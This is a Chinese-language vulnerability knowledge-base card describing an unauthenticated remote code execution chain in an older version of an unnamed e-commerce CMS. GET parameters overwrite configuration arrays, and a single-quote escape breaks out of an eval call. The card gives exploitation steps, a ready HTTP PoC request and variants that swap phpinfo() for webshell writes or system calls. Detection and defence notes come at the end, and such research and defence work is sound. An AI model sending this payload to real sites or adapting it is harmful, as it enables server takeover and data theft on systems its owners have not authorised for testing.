---
id: web-php-rce-ecommerce-cms-config-load-order-var-overwrite-news-eval-escape
title: 某电商 CMS 低版本前台任意代码执行：配置先加载后 $$key 全局变量注册（无 addslashes）覆盖 $ym_allsort/$ym_idsort，global_news.php 的 eval 拼接 code 字段单引号逃逸执行 PHP 代码
type: scenario
domain: web
path: web/php/rce
technique: ecommerce-cms-config-load-order-global-var-overwrite-news-eval-escape
tags:
- cms
- ecommerce-cms
- php
- rce
- eval
- variable-overwrite
- global-variable-registration
- addslashes
- config-overwrite
- 未授权
- 前台
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1432
  verified_at: '2026-12-20T16:35:34+08:00'
  notes: 已对照原文及全部 16 张截图核对：index.php 路由、StopAttack 过滤、配置先加载后 $$key 注册（无 addslashes）、global_news.php eval 拼接 code 字段、get_parents 不递归条件、单引号逃逸 payload 与 phpinfo 回显均与原文一致；高版本修复（注册提前+addslashes）与原文一致；未实测
url: /docs/web/php/rce/web-php-rce-ecommerce-cms-config-load-order-var-overwrite-news-eval-escape/
draft: false
kb_aliases:
- 某电商 CMS eval 单引号逃逸
- 全局变量注册覆盖配置变量
- ym_allsort ym_idsort 变量覆盖
- global_news.php eval
- get_parents 递归
- 前台无需登录任意代码执行
---

## 一句话结论

某电商 CMS 低版本唯一入口 index.php 按 `p` 调度：`p=n-xxx` 时 `include inc/function/global_news.php`。global.php **先**加载配置文件 `config/shop_config.php`（得到 `$ym_allsort`/`$ym_idsort` 等分类数组），**后**用 `foreach($_GET as $key=>$value) $$key = $value;` 注册全局变量且不加 addslashes → GET 参数可直接覆盖配置变量；`global_news.php` 里 `eval('$thisarr = '.$tttemp.';')`，`$tttemp` 由 `get_parents($pageid,$ym_idsort)` 返回行的 `code` 字段拼进单引号（`"['".$rs['code']."']['son']"`）。令 `ym_allsort[xxx][id]=1` 控制 `$pageid`、`ym_idsort[1][code]=121'][ '1'];phpinfo();exit();//` 做单引号逃逸，即可前台未授权执行任意 PHP 代码（原文 phpinfo 验证）。

## 原理

- **入口分发**：index.php 唯一入口，`$p=isset($_GET['p'])?addslashes($_GET['p']):'';`（trim 后为空则 `index`），先 `require("./inc/function/global.php")`，再 `switch($p)`：`admin` → global_admin，`install` → install/index，default 分支 `if(strpos($p,"n-")===0 || $ym_url_path[0]==='news'){ include("./inc/function/global_news".Ext); } else { include("./inc/function/global_page".Ext); }`。伪静态 `.htaccess` 把 `/n-xxx.html` 重写成 `p=n-xxx`。
- **全局过滤 StopAttack**：global.php 顶部用 `$getfilter/$postfilter/$cookiefilter` 正则 + `StopAttack($key,$value,$filter)` 对 `$_GET/$_POST/$_COOKIE` 逐项 `urldecode` 后 `preg_match`，命中直接 `print "网址有误~"; exit();`（POST 仅在 `$_GET['p']!='admin'` 时过滤）。正则覆盖 `(and|or)…(=|>|<|\bin\b|\blike\b)`、`/*…*/` 注释、`<script`、`\bEXEC\b`、`UNION.+?SELECT`、`UPDATE.+?SET`、`INSERT INTO` 等——本 payload（数组参数 + 单引号 + `phpinfo()`）一条都不命中，能过过滤。
- **加载顺序缺陷（核心）**：global.php 先 `define('Webfile','./config/shop_config.php')`，`require("./config/config.php"); include(Webfile);` 载入 `$ym_allsort`、`$ym_idsort` 等分类数组；**之后**才做变量注册：
  ```php
  if (!empty($_GET)){ foreach($_GET AS $key => $value) $$key = $value; }
  if (!empty($_POST)){ foreach($_POST AS $key => $value) $$key = $value; }
  ```
  既没有 addslashes，又在配置之后执行 → GET 里的 `ym_allsort[...]`、`ym_idsort[...]` 会把已加载的配置变量整个覆盖（原文用 `?ym_allsort[id]=112` 验证输出 `array(1) { 'id' => string '112' }`）。
- **`n-xxx` 下的 `$p` 与 `$pageid`**：global_news.php 开头 `$tp=explode("/",$p); $p=count($tp)>1?$tp[count($tp)-1]:$p; $pp=explode("-", $p); if($ym_url_path[0] !== 'news'){ $p = $pp[1]; }` —— 非 news 路径下 `$p` 取 `n-xxx` 的 `xxx`；随后 `$pageid=$ym_allsort[$p]['id'];`（`$name/$txt/$type/$url/...` 也都取自 `$ym_allsort[$p]`）。于是 `$pageid` 由被覆盖的 `$ym_allsort` 控制。
- **eval 点**（在 else 分支内，需让程序走到该分支）：
  ```php
  $navarr=get_parents($pageid, $ym_idsort);
  $tttemp='$sort';
  foreach ($navarr as $rs){
    $subnav .= ' &gt; <a href="'.$rs['url'].'">'.$rs['title'].'</a>';
    $tttemp .="['".$rs['code']."']['son']";
  }
  eval('$thisarr = '.$tttemp.';');
  ```
- **get_parents**：
  ```php
  function get_parents($id = 0, $list, $pid = 'pid'){
    if ($list[$id][$pid]!=0){ $arr = get_parents($list[$id][$pid], $list); }
    $arr[] = $list[$id];
    return $arr;
  }
  ```
  `$list` 即被覆盖的 `$ym_idsort`。让 `$ym_idsort[1]` 只带 `code` 键（无 `pid` → `$list[1]['pid']` 为 null，`null != 0` 为假）就不递归，直接 `$arr[]=$ym_idsort[1]` 返回一行，循环里 `$rs['code']` 就是注入的 `ym_idsort[1][code]`。
- **单引号逃逸**：`$rs['code']` 被拼进 `"['"…"']['son']"` 的单引号里。`code = 121'][ '1'];phpinfo();exit();//` 时：
  `$tttemp = $sort['121'][ '1'];phpinfo();exit();//']['son']`
  `eval('$thisarr = '.$tttemp.';')` → `$thisarr = $sort['121'][ '1'];phpinfo();exit();//['son'];`
  先执行赋值，再 `phpinfo();exit();`（`//` 注释掉尾部 `['son'];`）。原文的简化示例是 `code = '];phpinfo();exit();//` → `$thisarr = $sort['xxx'];phpinfo();exit();//['son'];`。
- **高版本修复**：顺序调换为先变量注册（并加 addslashes）：`foreach($_GET AS $key => $value) $$key = addslashes_yec($value);`、`foreach($_POST ...)` 在 `define('Webfile',...)`/`include` 之前执行 → 注册值被随后加载的配置覆盖，覆盖不了 `$ym_allsort`/`$ym_idsort`，单引号也被转义，故高版本无法利用。

## 触发条件

- 目标为某电商 CMS 的低版本（原文：高版本已修复——调整了变量注册与配置加载顺序并加 addslashes；低版本实测 PHP 5.6.27、Apache 2.4.23 (Win32)、mod_fcgid）。
- 伪静态（`.htaccess`）生效，可用 `/n-xxx.html` 形式访问（`p=n-xxx` → global_news.php）；前台无需登录。
- 走非 news 路径分支（`$ym_url_path[0] !== 'news'`，`$p=$pp[1]`），能进入 `global_news.php` 的 eval 分支。
- 全局过滤 StopAttack 的正则不被 payload 命中（无 and/or 比较、注释符、`<script`、EXEC、union select 等）。

## 利用步骤

1. 确认站点为该电商 CMS 低版本、伪静态生效（`/n-xxx.html` 可访问，`p` 被重写为 `n-xxx`）。
2. `ym_allsort[xxx][id]=1`：覆盖 `$ym_allsort` 使 `$pageid = 1`（`$p` 取 `n-xxx` 的 `xxx`）。
3. `ym_idsort[1][code]=121'][ '1'];phpinfo();exit();//`：覆盖 `$ym_idsort`，`get_parents(1,$ym_idsort)` 因 `pid` 为 null 不递归、返回 `[ym_idsort[1]]`，`$rs['code']` 为注入串。
4. 发 `GET /n-xxx.html?ym_allsort[xxx][id]=1&ym_idsort[1][code]=121%27][%271%27];phpinfo();exit();//` → eval 后执行 `phpinfo();exit();`，页面回显 phpinfo（原文验证 PHP 5.6.27）。
5. 将 `phpinfo()` 换成任意 PHP 代码（写 webshell、读文件等）即可。

## PoC

```http
GET /n-xxx.html?ym_allsort[xxx][id]=1&ym_idsort[1][code]=121%27][%271%27];phpinfo();exit();// HTTP/1.1
Host: <target>
```

```text
# 拼接结果
$tttemp          = $sort['121'][ '1'];phpinfo();exit();//']['son']
eval('$thisarr = '.$tttemp.';')
→ $thisarr = $sort['121'][ '1'];phpinfo();exit();//['son'];
# 响应出现 phpinfo() 输出页（原文环境 PHP Version 5.6.27）
```

```text
# 原文简化示例：ym_idsort[1][code] = '];phpinfo();exit();//
# → $thisarr = $sort['xxx'];phpinfo();exit();//['son'];
```

说明：仅用于授权测试/漏洞研究。

## 变体与关联

- 库内另一篇同为「某电商 CMS」（同类 `ym_*` 命名、`addslashes_yec`、`.html` 伪静态）的前台 API SQL 注入卡：[[web-generic-sqli-api-hardcoded-access-token-unquoted-goods-id]]（同 CMS、不同漏洞面）。
- 全局变量注册覆盖类：[[web-generic-sqli-variable-overwrite-str-replace-table-addslashes-nul-bypass]]、[[web-php-waf-whitelist-get-p-admin-post-unfiltered-variable-overwrite]]、[[web-generic-auth-php-variable-variable-config-array-bypass]]、[[web-generic-file-upload-ueditor-action-upload-config-variable-register-overwrite]]。
- 其它 CMS 前台 eval 注入：[[web-php-rce-seacms-search-area-eval-code-exec]]（直接参数进 eval 的场景，与本卡「配置变量覆盖 + 单引号逃逸」路径不同）。
- 变体：把 `ym_idsort[1][code]` 的逃逸串换成任意 PHP 代码（`file_put_contents` 写 webshell、`system` 等）；`ym_idsort` 的键 `1` 只要与 `ym_allsort[xxx][id]` 的取值一致即可；`$pageid` 为 0/缺失时 `get_parents` 行为不同，需对应调整。
- 边界：仅低版本可用，高版本（注册提前 + addslashes）已不可利用；`p` 本身在 index.php 被 addslashes，但本链不依赖 `p` 里带引号；payload 依赖走 `$ym_url_path[0] !== 'news'` 的 `$p=$pp[1]` 分支。

## 检测与防御

- 检测：访问日志中 `*.html?` 查询串出现 `ym_allsort[`、`ym_idsort[`、`[code]=` 等数组参数（尤其值含 `%27`/`'`/`phpinfo`）；同一来源对 `n-*.html` 页面携带分类变量的请求。
- 防御：升级到高版本（变量注册提前到配置加载前并加 addslashes）；代码层杜绝配置加载后再做 `$$key=$value` 全局注册；eval 不要拼接来自数据库/变量的 `code` 等字段（改用白名单/数组取值）；对输入统一过滤与转义，WAF 规则拦截分类数组参数中的引号与括号组合。
- 备注：该链为「任意 PHP 代码执行」，PHP 层 `disable_functions` 不能兜底（可写文件/调用未禁用函数）。
